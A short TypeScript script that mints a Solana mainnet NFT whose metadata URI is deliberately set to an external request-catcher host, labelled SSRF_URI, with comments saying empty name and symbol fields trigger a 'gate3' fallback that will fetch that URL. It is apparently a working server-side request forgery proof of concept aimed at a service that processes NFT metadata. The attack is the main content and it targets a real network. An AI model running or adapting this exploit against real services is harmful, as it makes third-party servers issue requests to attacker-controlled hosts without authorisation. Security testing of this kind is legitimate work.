import { createUmi } from "@metaplex-foundation/umi-bundle-defaults";
import {
  createNft,
  mplTokenMetadata,
} from "@metaplex-foundation/mpl-token-metadata";
import {
  keypairIdentity,
  generateSigner,
  percentAmount,
  createSignerFromKeypair,
} from "@metaplex-foundation/umi";
import { readFileSync } from "fs";

const SSRF_URI = "https://kska1z9g.instances.httpworkbench.com/nft.json";
const RPC_URL  = "https://api.mainnet-beta.solana.com";

const umi = createUmi(RPC_URL).use(mplTokenMetadata());

// Load the wallet.json we generated with web3.js
const rawKey  = JSON.parse(readFileSync("./wallet.json", "utf-8"));
const umiKeypair = umi.eddsa.createKeypairFromSecretKey(new Uint8Array(rawKey));
const signer  = createSignerFromKeypair(umi, umiKeypair);
umi.use(keypairIdentity(signer));

const mint = generateSigner(umi);

console.log("Wallet address:", umiKeypair.publicKey);
console.log("Mint address:  ", mint.publicKey);
console.log("SSRF URI:      ", SSRF_URI);

const { signature } = await createNft(umi, {
  mint,
  name:                    "",       // empty — triggers gate3 fallback
  symbol:                  "",       // empty
  uri:                     SSRF_URI, // gate3 will GET this
  sellerFeeBasisPoints:    percentAmount(0),
  isMutable:               true,
}).sendAndConfirm(umi);

console.log("\n✅ Minted");
console.log("Signature:", Buffer.from(signature).toString("base64"));
console.log(`Explorer: https://explorer.solana.com/address/${mint.publicKey}`);
